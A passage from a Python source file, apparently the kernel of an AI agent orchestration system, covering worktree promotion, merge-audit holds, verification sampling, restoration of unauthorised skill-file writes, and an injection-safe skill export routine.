            # The shared branch is only advanced through `promote_worktree`, which takes
            # the per-repository flock, rebases onto the current tip, re-runs checks when
            # it had to rebase, and routes critical diffs to the merge-audit queue.
            promo = None
            if wt_info is not None and env["outcome"] != "failure":
                promo = workspace.promote_worktree(
                    wt_info, runtime_dir=self.home.runtime_dir,
                    checks=lambda: self.run_checks(self.work.get(work["id"])),
                    grade=self._effective_grade_for_promotion(work))
                if promo.get("reason") in ("conflict", "checks", "unresolved"):
                    self.work.release(
                        run_id, "failed",
                        f"promotion failed: {promo.get('reason')}: {promo.get('detail', '')}"[:400])
                    # THE FAILED PROMOTION IS A TERMINAL RUN. `release` closes the run with the
                    # kernel's hook, which drops the reservation and the path claims, but a run
                    # whose close path never fired (a refusal here, a crash between the two)
                    # would otherwise hold this run's claims for the full 3600 s lease and
                    # starve a parallel worker that wants the same paths.
                    self._release_path_claims(run_id)
                    return {"promotion": promo, "stage": stage, "change_set": change_set_data,
                            "run": self.work.get_run(run_id), "outcome": "promotion_failed"}
            out = self.work.submit_execute(run_id, env, exit_code)
            if change_set_data is not None:
                out["change_set"] = change_set_data
            # THE ACCEPTED RESULT IS THE PROMOTION POINT. The worktree was created at
            # claim and never merged or collected: the shared tree never saw the work,
            # and every run leaked a checkout and a branch. It is collected only once
            # it is merged -- or left intact for the auditor when the diff is critical.
            if promo is not None:
                out["promotion"] = promo
                if promo.get("reason") == "audit_required":
                    self._hold_for_merge_audit(run, work, node, promo)
                elif promo.get("promoted") or promo.get("reason") == "no changes":
                    try:
                        workspace.cleanup_worktree(wt_info, remove_branch=bool(promo.get("promoted")))
                        with write_txn(self.wconn):
                            self.wconn.execute("DELETE FROM settings WHERE key=?",
                                               (f"work_workdir:{work['id']}",))
                    except workspace.WorkspaceError as e:
                        promo["cleanup_error"] = str(e)
            elif wt_info is not None:
                try:
                    workspace.cleanup_worktree(wt_info)
                except workspace.WorkspaceError:
                    pass
            if (self.config.get("isolation") or {}).get("path_claims"):
                workspace.PathClaimRegistry(self.home.runtime_dir / "claims.sqlite3").release_owner(run_id)
            self._pin_artifacts(work, env, run_id)
            self._hold_direct_skill_writes(work["id"], self.work.output(node["id"]), env)  # whatever the outcome
            v = self.work.latest(work["id"], "verify", "ready")
            if v and defer:
                with write_txn(self.wconn):
                    self.wconn.execute("UPDATE tasks SET blocked_reason=? WHERE id=?", (HELD, v["id"]))
                out["post_execute"] = "deferred to the kernel"
            else:
                out.update(self.post_execute(work["id"]))
        elif stage == "verify":
            out = self.verify(node["id"], env["verdict"], env["note"], run_id=run_id)
        else:
            # `retro` and `repair` are two queues with one terminal step; dispatch on what the node
            # actually is rather than on the caller's expectation.
            submit = self.work.submit_repair if stage == "repair" else self.work.submit_retro
            out = submit(run_id, env, exit_code)
            if out["operations"]:
                out["operations"] = self._operations_from_items(out["operations"], None, f"emp:{run['employee_id']}")
            if work.get("task_class") in ("retro", "repair") and work.get("dept_id"):
                self._ack_proposals(work["dept_id"])
        # H-04: usage is recorded for every stage — what the harness measured in usage.json wins
        # over the envelope's claim (§11), and a run that reports no build falls back to its
        # driver's build_cmd so pass rates always group by something (H10). Execute recorded
        # its usage before its judge ran, above.
        if stage != "execute":
            u = self._run_usage(run, env)
            if u:
                self.work.set_run_usage(run_id, u.get("tokens_in"), u.get("tokens_out"), u.get("cost"),
                                         u.get("tool_calls"), u.get("duration_s"), u.get("build"))
                if not self.readonly:
                    self.budget_ledger.reconcile(
                        run_id, tokens_in=u.get("tokens_in"), tokens_out=u.get("tokens_out"), cost=u.get("cost"))
            elif not self.readonly:
                pol, _ = self._cumulative_budget(self._dept_slug(work.get("dept_id")))
                if pol is not None:
                    self.budget_ledger.reconcile(run_id)
        # H3: refusals the harness recorded under policy.json are blockers, never
        # breaches — surface them on the run's event trail and in the submit output so
        # rework/retro sees why the stage shrank from its plan.
        #
        # The envelope is the body's own hand-in and stays authoritative. Measured 2026-10-21:
        # `refusals.jsonl` is written by harnesses into the run directory and read by nothing in
        # the kernel, so a body that records a refusal the harness's own way — and does not mirror
        # it into its envelope — has it silently dropped, and the blocker H-03 promises never
        # reaches the verifier. Read the file when the envelope has nothing to say.
        refusals = env.get("refusals") or disk_refusals
        if refusals:
            note = "; ".join(f"{r.get('tool', '?')}: {r.get('reason', '?')}" for r in refusals)[:400]
            with write_txn(self.wconn):
                self.work._event("run", run_id, None, None, f"policy refusal: {note}")
            out["refusals"] = refusals
        # M-1: the result is already committed above, so a memory failure must not be able to fail
        # the submit — that reads to an agent as "my result was rejected" and invites a retry of a
        # submission that already landed. The lesson is lost, the work stands, and the loss is on
        # the run's own trail where a retro can see it. An instance that runs unattended cannot
        # have its work gated on its bookkeeping.
        # ADMISSION IS NOW DECIDED ON THE COMPLETE EVIDENCE. For an execute run the
        # `[checks]` results and the work's own status exist only after `post_execute`
        # ran above, so this is the first point at which one authoritative verdict can
        # gate both memory consolidation and the response's `durable_admission`.
        if stage == "execute":
            pre_admission = evidence.classify_output_status(
                stage, env, checks=out.get("checks"),
                verified=bool((out.get("work") or {}).get("status") == "done"),
                witness_report=witness_report)
            if contradictions or not evidence.memory_admission_allowed(pre_admission, env):
                env = {**env, "_admission_blocked": True}
            if (out.get("promotion") or {}).get("reason") == "audit_required":
                env = {**env, "_admission_blocked": True}
        try:
            out["memory"] = self._consolidate(work, run, env, emp, stage)
        except Exception as e:
            out["memory"] = {"error": f"{type(e).__name__}: {e}"}
            with write_txn(self.wconn):
                self.work._event("run", run_id, None, None,
                                 f"memory consolidation failed ({type(e).__name__}: {e}); "
                                 f"the result stands, the lesson was not recorded")
        out["proposals_routed"] = self._route_proposals(work, env, emp)
        out["verification_status"] = evidence.classify_output_status(
            stage, env, checks=out.get("checks"),
            verified=bool((out.get("work") or {}).get("status") == "done"),
            witness_report=witness_report)
        if witness_report is not None:
            out["witnesses"] = witness_report
        # A4: TWO PEERS' CLAIMS CAN DISAGREE AT THE SAME `path:line`, AND NOTHING ON THIS PATH
        # READ THEM. `detect_contradictions` and `durable_admission_allowed` were correct,
        # tested, and reachable only from a test -- so the verifier could not see a conflict the
        # envelope carried, and no reader could see WHY a lesson was not promoted to a fact.
        # Both land beside `verification_status`, which is the verifier's own output, rather than
        # in a report nothing downstream opens. Promotion itself is NOT gated here: that is a
        # policy change with its own evidence, and this row is what a reader needs before it.
        out["contradictions"] = contradictions
        out["durable_admission"] = {
            "allowed": evidence.durable_admission_allowed(out["verification_status"], env),
            "support": out["verification_status"].get("claim_support_status")}
        if contradictions:
            with write_txn(self.wconn):
                self.work._event("run", run_id, None, None,
                                 "peer claims disagree: " +
                                 "; ".join(c["locus"] for c in contradictions)[:400])
        return {**out, "stage": stage}

    def _hold_for_merge_audit(self, run: dict, work: dict, node: dict, promo: dict) -> None:
        """Park a critical change for an independent auditor instead of merging it.

        The execute result is already recorded, but its verify stage is cancelled and the
        work is blocked: the change has not landed, so nothing downstream may call it done.
        Approval re-adds the verify stage once the auditor's merge advances the branch.
        """
        from holon.execution import workspace
        audit_id = (promo.get("audit") or {}).get("id")
        if not audit_id:
            return
        workspace.annotate_merge_audit(self.home.runtime_dir, audit_id,
                                       work_id=work["id"], run_id=run["id"], node_id=node["id"])
        with write_txn(self.wconn):
            v = self.work.latest(work["id"], "verify", "ready")
            if v is not None:
                self.work._set(v["id"], "cancelled",
                               f"critical merge held for auditor ({audit_id})", "kernel")
            self.work._set(work["id"], "blocked",
                           f"critical merge awaiting auditor: {audit_id}", "kernel")
            self.work._event("run", run["id"], None, None,
                             f"critical merge queued for auditor: {audit_id}")

    def resolve_merge_audit(self, audit_id: str, *, approve: bool, actor: str,
                            note: str = "") -> dict:
        """Accept or reject a queued critical merge, then resume or fail its work.

        An approval lands the branch, so the worktree the diff was queued in has done its job
        and is collected here -- before the verify stage is re-added, so a later crash in this
        method cannot leave the checkout behind with the work already reopened. The `work_workdir`
        pointer goes too: leaving it set points the next run's isolation at a directory that is
        no longer the work's.
        """
        from holon.execution import workspace
        item = workspace.decide_merge_audit(self.home.runtime_dir, audit_id, approve=approve,
                                            actor=actor, note=note)
        work_id = item.get("work_id")
        if work_id:
            with write_txn(self.wconn):
                if approve:
                    # The queued payload IS the worktree info (`repo`, `worktree`, `branch`), so the
                    # approver's merge lands the branch and this collects the checkout it was queued
                    # in. The `work_workdir` pointer goes too: leaving it set points the next run's
                    # isolation at a directory that is no longer the work's.
                    try:
                        workspace.cleanup_worktree(item, remove_branch=True)
                    except (workspace.WorkspaceError, OSError) as e:
                        self.work._event("run", audit_id, None, None,
                                         f"merge-audit cleanup failed: {type(e).__name__}: {e}")
                    self.wconn.execute("DELETE FROM settings WHERE key=?",
                                       (f"work_workdir:{work_id}",))
                    self.work._set(work_id, "open", f"merge audit {audit_id} approved", actor)
                    self.work._add_stage(self.work.get(work_id), "verify", [item.get("node_id")])
                else:
                    self.work._finish(self.work.get(work_id), "failed",
                                      f"merge audit {audit_id} rejected: {note}"[:400], actor)
        return item

    def post_execute(self, work_id: str) -> dict:
        """What follows an execute result, in the kernel's process: machine checks, then the lane's
        verification (rubric judge) or trusted sampling. Idempotent and exclusive: a held verify stage is
        taken by one process at a time; if this process dies, the heartbeat retakes it."""
        v = self.work.latest(work_id, "verify", "ready")
        if not v:
            return {}
        with write_txn(self.wconn):
            if v["blocked_reason"] in (HELD, CHECKING) and not self.wconn.execute(
                    "UPDATE tasks SET blocked_reason=?, updated_at=? WHERE id=? AND blocked_reason=?",
                    (CHECKING, now(), v["id"], HELD)).rowcount:
                return {"post_execute": "already running"}
        ex = self.work.get(self.work.needs(v["id"])[0])
        o = self.work.output(ex["id"])
        env, run = {**o["body"], "documentation": o["documentation"]}, self.work.get_run(o["run_id"])
        out: dict = {}
        try:
            if env["outcome"] != "failure":
                checks = self.run_checks(self.work.get(work_id))
                out["checks"] = checks
                if checks and not all(c["ok"] for c in checks):
                    failed = [c for c in checks if not c["ok"]]
                    note = "Machine checks failed (run by the kernel; no verifier was spent):\n" + "\n".join(
                        f"- `{c['command']}` exited {c['exit_code']}:\n```\n{c['tail']}\n```" for c in failed)
                    self._release(v["id"])
                    out["work"] = self.verify(work_id, "fail", note)["work"]
            if not out.get("checks") or all(c["ok"] for c in out["checks"]):
                self._release(v["id"])
                w = self.work.get(work_id)
                skipped = self._lane_verification(w, run, env) if w["lane"] in ("fast", "script") \
                    else self._sample_verification(w, run, env)
                out["verification_skipped"] = bool(skipped)
                if skipped:
                    out["work"] = skipped
                    if skipped["status"] == "done":
                        out["skill_changes"] = self.apply_skill_changes(skipped)
        finally:
            self._release(v["id"])  # whatever happened, a verifier may now look
        return out

    def _release(self, stage_id: str) -> None:
        with write_txn(self.wconn):
            self.wconn.execute("UPDATE tasks SET blocked_reason=NULL WHERE id=? AND blocked_reason IN (?,?)",
                               (stage_id, HELD, CHECKING))

    def held_checks(self) -> list[str]:
        """Works whose result waits for the kernel's checks: held over a minute (the dispatcher had its
        chance), or checking for over an hour (that process died)."""
        a = (datetime.now(timezone.utc) - timedelta(minutes=1)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        b = (datetime.now(timezone.utc) - timedelta(hours=1)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        with write_txn(self.wconn):
            self.wconn.execute("UPDATE tasks SET blocked_reason=? WHERE stage='verify' AND status='ready' AND "
                               "blocked_reason=? AND updated_at<?", (HELD, CHECKING, b))
        return [r[0] for r in self.wconn.execute("SELECT parent_id FROM tasks WHERE stage='verify' AND status='ready' "
                                                 "AND blocked_reason=? AND updated_at<?", (HELD, a))]

    # ── skills are written by the kernel, after verification; a direct write is taken back and held ──
    def _skill_files(self, slug: str) -> dict[str, str]:
        layer = self.skills.instance / f"@{slug}" if self.skills.instance else None
        if not layer or not layer.is_dir():
            return {}
        return {str(p.relative_to(layer)): p.read_text(errors="replace") for p in sorted(layer.rglob("*.md"))}

    def _snapshot_skills(self, run_id: str, slug: str) -> None:
        with write_txn(self.wconn):
            self.wconn.execute("INSERT OR REPLACE INTO settings VALUES (?,?)",
                               (f"skills:{run_id}", json.dumps({"dept": slug, "files": self._skill_files(slug)})))

    def _hold_direct_skill_writes(self, work_id: str, output: dict, env: dict) -> dict:
        """An executor that edited its department's skill files directly (it could, without isolation) has
        changed how the department works before anyone verified it. The kernel restores the files as they
        were when the run started; an edit its approved plan named becomes a proposed `skill_changes` entry,
        applied only if verification passes; any other edit is a breach, recorded for the Chair."""
        raw = self._setting(f"skills:{output['run_id']}") if output.get("run_id") else None
        if not raw:
            return env
        snap = json.loads(raw)
        slug, before, now_ = snap["dept"], snap["files"], self._skill_files(snap["dept"])
        changed = sorted(f for f in set(before) | set(now_) if before.get(f) != now_.get(f))
        if not changed:
            return env
        plan = self.work.approved_plan(work_id)
        named = set(((plan or {}).get("output") or {"body": {}})["body"].get("writes") or [])
        layer = self.skills.instance / f"@{slug}"
        held, breached = list(env.get("skill_changes") or []), []
        for f in changed:
            p = layer / f
            if f in before:
                p.write_text(before[f])
            elif p.exists():
                p.unlink()
            skill, _, file = f.partition("/")
            if f"skill:{f}" in named and f in now_ and not any(c["skill"] == skill and c["file"] == file for c in held):
                held.append({"skill": skill, "file": file, "content": now_[f],
                             "why": "written directly by the executor; held by the kernel until verified"})
            elif f"skill:{f}" not in named:
                breached.append(f)
        body = {**output["body"], "skill_changes": held}
        with write_txn(self.wconn):
            self.wconn.execute("UPDATE outputs SET body=? WHERE id=?", (json.dumps(body, ensure_ascii=False), output["id"]))
            self.work._event("task", work_id, None, None, (f"skill writes held for verification: {changed}"
                             + (f"; lane breach: skill files the plan did not name were restored: {breached}"
                                if breached else ""))[:900], actor="kernel")
        return {**env, "skill_changes": held}

    def _canonical_writes(self, env: dict, work: dict) -> dict:
        """A plan that names a file in its department's skill layer by path means a skill change: it becomes
        `skill:<skill>/<file>`, so it is graded as one, its executor returns the file in `skill_changes`, and
        it lands only when verified. Any other path into the instance (databases, config) is kernel state no
        plan may write: it is kept as named, which grades it beyond the department's reach."""
        slug = self._dept_slug(work.get("dept_id"))
        if not slug or not env.get("writes") or not self.skills.instance:
            return env
        layer = (self.skills.instance / f"@{slug}").resolve()
        out = []
        for w in env["writes"]:
            p = Path(w).expanduser() if isinstance(w, str) and not w.startswith("skill:") else None
            rel = p.resolve().relative_to(layer) if p and p.is_absolute() and p.resolve().is_relative_to(layer) else None
            out.append(f"skill:{rel.parts[0]}/{'/'.join(rel.parts[1:])}" if rel and len(rel.parts) >= 2 else w)
        return {**env, "writes": out}

    def _consolidate(self, work: dict, run: dict, env: dict, emp: dict | None, stage: str) -> dict:
        if not any(env.get(k) for k in ("learnings", "decisions", "blockers", "terrain", "open_questions")) \
                and stage != "execute":
            return {"items": [], "promotions": []}
        dept_scope = self._dept_scope(work["dept_id"]) or (f"dept:{emp['dept']}" if emp else None)
        mem = self.memory.consolidate(work, run["id"], env, run["employee_id"], dept_scope, stage=stage)
        mem["promotions"] = self._promote(mem.pop("lessons"), emp)
        return mem

    def _route_proposals(self, work: dict, env: dict, emp: dict | None) -> int:
        """Proposals from any stage go to the department's steward as messages; the steward's retro consumes them."""
        props = env.get("proposals") or []
        dept = self._dept_slug(work["dept_id"]) or (emp["dept"] if emp else EXECUTIVE)
        for p in props:
            body = p if isinstance(p, str) else f"{p['title']}: {p['intent']}"
            self.work.post_message(f"emp:{emp['id']}" if emp else self.actor, f"dept:{dept}", body,
                                   kind="proposal", task_id=work["id"])
        return len(props)

    def _ack_proposals(self, dept_id: str) -> None:
        props = self.work.messages(to_refs=[f"dept:{self._dept_slug(dept_id)}"], kind="proposal", unacked=True,
                                   limit=500)
        self.work.ack([m["id"] for m in props])

    def _sample_verification(self, work: dict, run: dict, env: dict) -> dict | None:
        """Trusted G0 work is verified on a sample (autonomy.verify_sample_rate); the rest closes unverified.
        Trusted = the executor's last `trusted_after` verified results in this task class all passed.
        A result carrying blockers never closes unverified (H-03): nobody may sample away the
        decision on what it refused or shrank from."""
        if work["status"] != "open" or env["outcome"] != "success" or not run["employee_id"] \
                or env.get("blockers"):
            return None
        plan = self.work.approved_plan(work["id"])
        if not plan or plan["grade"] != 0:
            return None
        # ONLY `production` KEEPS THE DEPARTMENT'S SAMPLING POLICY. Every other state -- testing,
        # proposed, or none at all -- is verified in full, because the flip is what grants the
        # right to be sampled. Asking through `state_of` rather than a local cache is deliberate:
        # the lifecycle row is the authority, and a second copy is the split brain round 34 closed.
        state = None
        if self.lifecycle is not None:
            for kind in vocab.AUTOMATION_KINDS:
                try:
                    state = self.lifecycle.state_of(kind, work["id"]) or state
                except Exception:
                    state = state
        state = state or self._automation_state(work["id"])
        if state != "production":
            return None
        pol = self.org.policy(work["dept_id"])
        streak = self.work.executor_streak(run["employee_id"], work.get("task_class"))
        if streak < pol["trusted_after"] or autonomy.sampled(f"verify:{run['id']}", pol["verify_sample_rate"]):
            return None
        return self.work.skip_verification(
            work["id"], f"verification sampled out: trusted G0 work ({streak} consecutive verified passes; "
                        f"{pol['verify_sample_rate']:.0%} of such results are verified)")

    def _pin_artifacts(self, work: dict, env: dict, run_id: str) -> None:
        """A2: `artifacts` had no reader at all — the field is defined in the contract and named
        once in the executor skill, and no line of code consumed it, so a result's durable work
        rotted in `outputs` where only that result would ever see it, and an artifact pointer that
        stopped resolving was invisible.

        Each artifact the run actually produced is pinned to memory as an `artifact` item at the
        *work's* scope (the organization's record, not the employee's), with the run's id in the
        provenance so a reader can follow it back to the run that wrote it. A later identical
        artifact reinforces the same item rather than duplicating it, which is memory's own
        fingerprint rule. A `failure` is skipped: its artifacts are claims about work that did not
        finish, and pinning them would teach the organization to trust paths that may not exist."""
        if env.get("outcome") not in ("success", "partial"):
            return
        slug = self._dept_slug(work["dept_id"]) if work.get("dept_id") else None
        scope = f"dept:{slug}" if slug else "org"
        for a in env.get("artifacts") or []:
            if not isinstance(a, str) or not a.strip():
                continue
            try:
                self.memory.add_item(scope, "artifact", f"artifact: {a}", f"run:{run_id}")
            except ValueError:
                continue

    def _check_guard(self, work: dict, env: dict) -> None:
        """K-2: an incident fix's guard names a [checks.class] entry — the Chair authored the
        command; the fixer only names it. A guard carrying shell of its own is refused here: the
        heartbeat runs guards as its own user, which an employee's command must never become
        (2026-10-16 red team)."""
        g = env.get("guard")
        if not g or work.get("task_class") != "incident":
            return
        known = (self.config.get("checks") or {}).get("class") or {}
        if g.get("check") not in known:
            raise EnvelopeError([f"guard.check {g.get('check')!r} is not a [checks.class] entry "
                                 f"(have: {', '.join(sorted(known)) or 'none'}): a guard names a "
                                 "Chair-authored check, never a command of its own"])

    def _check_skill_changes(self, work: dict, env: dict) -> None:
        """An executor may change only the department skill files its approved plan named."""
        changes = env.get("skill_changes") or []
        if not changes:
            return
        plan = self.work.approved_plan(work["id"])
        named = set(((plan or {}).get("output") or {"body": {}})["body"].get("writes") or [])
        problems = []
        if not work.get("dept_id"):
            problems.append("skill_changes need work that belongs to a department")
        for i, c in enumerate(changes):
            f = Path(c["file"])
            if not skills_mod.NAME_RE.match(c["skill"]) or f.is_absolute() or ".." in f.parts or f.suffix != ".md":
                problems.append(f"skill_changes[{i}]: {c['skill']}/{c['file']} is not a skill markdown file")
            elif f"skill:{c['skill']}/{c['file']}" not in named:
                problems.append(f"skill_changes[{i}]: the approved plan does not list skill:{c['skill']}/{c['file']}")
        if problems:
            raise EnvelopeError(problems)

    # The artifacts a body has no reason to produce. A plan's `writes` is what the approver read
    # and authorized; a report, a summary or a scratch script that nobody asked for is the
    # markdown-sprawl the plan exists to prevent, and it was landing silently because `writes`
    # was only ever used to LABEL grounding (evidence.py). The check is a refusal, not a trim:
    # `holon submit` stops, names each unrequested file, and the body either deletes it or
    # re-plans with the approver seeing it.
    _SPRAWL_NAMES = ("REPORT.md", "SUMMARY.md", "NOTES.md", "REPORT.md.txt", "scratch.py", "scratch.sh")

    def _check_writes(self, work: dict, stage: str, env: dict) -> None:
        """An executor's deliverable set is what the approved plan named -- and nothing else.

        W2-3's VerificationScope absence gate, measured as absent: nothing compared the files a
        body actually wrote (`writes`) against the ones its plan declared, so an execute that
        produced REPORT.md beside its deliverable was graded exactly like one that did not.

        Its guard is the STAGE, not a field the body writes: an execute envelope has no
        `kind` (that is the plan's field, and it is what `contract.validate` keeps), so gating on
        `env["kind"] == "execute"` would read `None` for every real submission and the check
        would never fire. `submit` passes `stage`; the caller's own knowledge is the safer one.

        It refuses, it does not trim: dropping an unlisted file silently would remove evidence
        of what happened, and a body that wrote one has either misunderstood the plan or found
        work the plan should have carried."""
        if stage != "execute" or env.get("outcome") != "success":
            return
        declared = self.work.approved_plan(work["id"])
        named = set(((declared or {}).get("output") or {"body": {}})["body"].get("writes") or [])
        produced = [w for w in (env.get("writes") or []) if isinstance(w, str)]
        problems = []
        for w in produced:
            base = Path(w).name
            if w not in named and base in self._SPRAWL_NAMES:
                problems.append(f"{w}: the approved plan does not list this artifact, and a body that "
                                f"writes {base} beside its deliverable is creating markdown nobody "
                                f"asked for; either delete it before submitting, or re-plan with the "
                                f"artifact named so the approver sees it")
        if problems:
            raise EnvelopeError(problems)

    def apply_skill_changes(self, work: dict) -> list[dict]:
        """Write a verified work's skill changes into its department's layer, keep them only if the library
        still checks clean, then refresh every registered harness export."""
        ex = self.work.latest(work["id"], "execute", "done")
        body = ((self.work.output(ex["id"]) if ex else None) or {"body": {}})["body"]
        changes = body.get("skill_changes") or []
        slug = self._dept_slug(work.get("dept_id"))
        if not changes or not slug:
            return []
        layer = self.skills.instance / f"@{slug}"
        before = {}
        for c in changes:
            p = layer / c["skill"] / c["file"]
            before[p] = p.read_text() if p.exists() else None
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(c["content"])
        problems = [x for x in self.skills.check(slug) if any(x.startswith(c["skill"] + " ") for c in changes)]
        if problems:  # leave the library as it was
            for p, old in before.items():
                if old is None:
                    p.unlink()
                else:
                    p.write_text(old)
        applied = not problems
        with write_txn(self.wconn):
            for c in changes:
                self.work._event("skill", f"@{slug}/{c['skill']}/{c['file']}", None,
                                 "changed" if applied else "rejected",
                                 (c["why"] if applied else "; ".join(problems))[:500], actor="kernel")
        if applied:
            for name in {c["skill"] for c in changes}:
                pb = playbooks.read(self.skills, slug, name)
                if pb:
                    v = playbooks.bump(self.skills, slug, name, pb["version"])
                    with write_txn(self.wconn):
                        self.work._event("skill", f"@{slug}/{name}", f"v{pb['version']}", f"v{v}",
                                         f"playbook refined by {work['id']}", actor="kernel")
        exported = self.refresh_skill_exports() if applied else []
        return [{"skill": c["skill"], "file": c["file"], "applied": applied, "problems": problems,
                 "exported_to": exported} for c in changes]

    # ── skill exports: harnesses that load skills from disk get a copy; the kernel keeps them current ──
    def _exports_file(self) -> Path:
        return self.home.root / "config" / "skill-exports.json"

    def skill_exports(self) -> list[dict]:
        f = self._exports_file()
        return json.loads(f.read_text()) if f.exists() else []

    def export_skills(self, dest: Path, variables: dict, names: list[str] | None = None,
                      dept: str | None = None) -> list[Path]:
        """Export skills to a harness directory and remember it, so later skill changes reach it too."""
        out = self.skills.export(dest, variables, names, dept, writer=self._export_writer(dest))
        entry = {"dir": str(dest.resolve()), "names": names, "dept": dept, "variables": variables}
        regs = [r for r in self.skill_exports() if r["dir"] != entry["dir"]] + [entry]
        self._exports_file().parent.mkdir(parents=True, exist_ok=True)
        self._exports_file().write_text(json.dumps(regs, indent=2))
        return out

    def _export_writer(self, dest: Path):
        """The writer an export uses to land one rendered skill file.

        A harness's adapter home is inside the trust boundary's WRITE reach for the agent
        user, so the boundary hands the agent rwX over the whole tree -- the skills subtree
        included. Measured live 2026-11-01: a live harness home held 57 agent-owned skill files
        and the re-export refused with `Errno 13 Permission denied`, leaving the harness on
        skills that were stale from then on (and a stale skill looks exactly like no change).
        The export therefore detects its own exposure -- the file it is about to write, or its
        directory, is not the kernel user's -- and routes the write THROUGH the runner as the
        agent user, which is the one identity that can write there. `shutil.which`'s sibling
        sweep is the same answer for the harness's own tree; here it is a file write.

        The body crosses as an environment name, never inside the command string: the runner
        runs `shell=True`, and a skill body is markdown with every quote and dollar it likes,
        so quoting it into a command line would be the injection the boundary exists to stop
        (and a body with a stray backtick would run as a command substitution).
        """
        env_name = "HOLON_EXPORT_BODY"

        def writer(p: Path, body: str) -> None:
            iso = self.isolation
            if iso and not _kernel_owns(p):
                from holon.execution import isolation
                # the body crosses as a name, not as text in the command: the runner runs
                # `shell=True`, so a body with a quote or a backtick would be parsed. One
                # call per file keeps a failure attributable to the file that caused it.
                cmd = ('umask 022 && mkdir -p ' + shlex.quote(str(p.parent)) +
                       ' && printf %s "$HOLON_EXPORT_BODY" > ' + shlex.quote(str(p)))
                env = {**self._check_env(), env_name: body}
                # THE EXIT CODE IS THE ANSWER, NOT A DETAIL. Measured live 2026-11-23: this call's
                # result was discarded, so a REFUSED write returned normally and `export` reported
                # the skill as materialised -- three of fourteen skills never appeared in a harness
                # home and `doctor` counted 783 stale files with nothing anywhere saying why. A
                # harness on missing skills looks exactly like a harness with no new skills, which
                # is the silent failure the routing itself was introduced to end. Check it, and
                # name the file: an export that cannot write must stop, not shrug.
                # CWD MUST EXIST. The runner spawns the command IN `cwd`, and the skill directory is
                # the thing the command is about to create — so `cwd = p.parent` refused with exit
                # 127 ("can't cd there") on a harness home the kernel cannot mkdir in itself. Measured
                # live 2026-11-23: three of fourteen skills vanished and `doctor` counted 783 stale
                # files. The destination root exists (the boundary grants the agent the whole tree),
                # so walk up to the nearest ancestor that does and let the command's own `mkdir -p`
                # create the rest. One fix, and the routed write finally lands where it claims to.
                anchor = p.parent
                while not anchor.exists():
                    parent = anchor.parent
                    if parent == anchor:
                        break
                    anchor = parent
                code, _out, err = isolation.run(iso["runner"], cmd, str(anchor), env, 60)
                if code != 0:
                    raise SkillExportError(
                        f"could not export {p.name} to {p.parent}: the boundary's write failed "
                        f"(exit {code}){' -- ' + err.strip() if err.strip() else ''}")
            else:
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(body)
        return writer

    def refresh_skill_exports(self) -> list[str]:
        """Re-export every remembered export so a skill change reaches the harnesses.

        The writer matters here more than anywhere else: this is the path a running instance
        takes on every skill change, and a harness's adapter home is agent-owned (the
        boundary grants it as a WRITE root for the agent user, so `isolation apply` gives
        the agent `rwX` over the whole tree -- the skills subtree included). Measured live
        2026-11-04 while re-validating G12: this method called `export` WITHOUT the routing
        writer, so every refresh fell through to the default plain `write_text` and refused
        with `Errno 13 Permission denied` on the agent-owned tree -- while `export_skills`
        (the one-time registration) routed correctly. The harness was therefore served stale
        skills by every later change, which looks exactly like no change at all, and the
        registration path's success hid it. The byte-for-byte check that missed it compared
        the files on disk, and those files were old-but-valid rather than corrupt.
        """
        done = []
        for r in self.skill_exports():
            dest = Path(r["dir"])
            if dest.is_dir():
                self.skills.export(dest, r["variables"], r["names"], r["dept"],
                                   writer=self._export_writer(dest))
                done.append(r["dir"])
        return done

    def stale_skill_exports(self) -> list[str]:
        """Registered exports whose files no longer match what the library renders."""
        stale = []
        for r in self.skill_exports():
            d = Path(r["dir"])
            for name in r["names"] or self.skills.names(r["dept"]):
                m = self.skills.meta(name, r["dept"])
                for f in ["SKILL.md"] + m["files"]:
                    p = d / name / f
                    if not p.exists() or p.read_text() != self.skills.render(self.skills.read(name, f, r["dept"]),
                                                                            r["variables"]):
                        stale.append(f"{d}: {name}/{f}")
        return stale

    def classes_for(self, dept_slug: str | None) -> list[str]:
        """The task classes a department's work may carry ([classes] org + <slug>); empty = any. A shared
        taxonomy is what lets track records accrue, so earned authority and sampling can engage.
        The rule lives in the organization, so a hire's own record is checked against the same
        names the brief offers."""
        return self.org.classes_for(dept_slug)

    def _check_org_refs(self, env: dict, work: dict | None = None) -> None:
        problems = []
        home_dept = self._dept_slug(work.get("dept_id")) if work else None

        def class_ok(task_class: str | None, slug: str | None, where: str) -> None:
            allowed = self.classes_for(slug)
            if task_class and allowed and task_class not in allowed:
                problems.append(f"{where}: task class {task_class!r} is not one of {slug or 'the organization'}'s "
                                f"{allowed}")

        def emp_ok(eid: str, where: str) -> None:
            try:
                if self.org.employee(eid)["status"] == "retired":
                    problems.append(f"{where}: employee {eid} is retired")
            except LookupError:
                problems.append(f"{where}: no employee {eid}")

        def dept_ok(slug: str, where: str) -> None:
            try:
                self.org.dept(slug)
            except LookupError:
                problems.append(f"{where}: no department {slug}")

        if env.get("assignee"):
            emp_ok(env["assignee"], "assignee")
        if env.get("dept"):
            dept_ok(env["dept"], "dept")
        class_ok(env.get("task_class"), env.get("dept") or home_dept, "task_class")
        for key in ("children", "actions"):
            for i, c in enumerate(env.get(key) or []):
                if c.get("dept"):
                    dept_ok(c["dept"], f"{key}[{i}]")
                class_ok(c.get("task_class"), c.get("dept") or home_dept, f"{key}[{i}].task_class")
                if c.get("assignee"):
                    emp_ok(c["assignee"], f"{key}[{i}].assignee")
        if problems:
            raise EnvelopeError(problems)

    def _promote(self, lessons: list[dict], emp: dict | None) -> list[dict]:
        """Collective intelligence: employee lessons → department → organization."""
        if not emp or not lessons:
            return []
        threshold = int(self.config["memory"]["promotion_threshold"])
        members = [f"emp:{e['id']}" for e in self.org.employees(emp["dept"], include_retired=True)]
        dept_scopes = [f"dept:{d['slug']}" for d in self.org.depts()]
        promoted = []
        for item in lessons:
            up = self.memory.promote_recurring(item, members, f"dept:{emp['dept']}", threshold)
            if up:
                promoted.append({"to": f"dept:{emp['dept']}", "item": up["id"], "from": up["from_scopes"]})
                org_up = self.memory.promote_recurring(up, dept_scopes, "org", threshold)
                if org_up:
                    promoted.append({"to": "org", "item": org_up["id"], "from": org_up["from_scopes"]})
        return promoted

    def _contract_breach(self, run: dict, problems: list[str], driver_output: dict | None,
                         exit_code: int | None) -> dict:
        """An employee that did not honor the result contract. Observe-stage runs fail and the stage returns
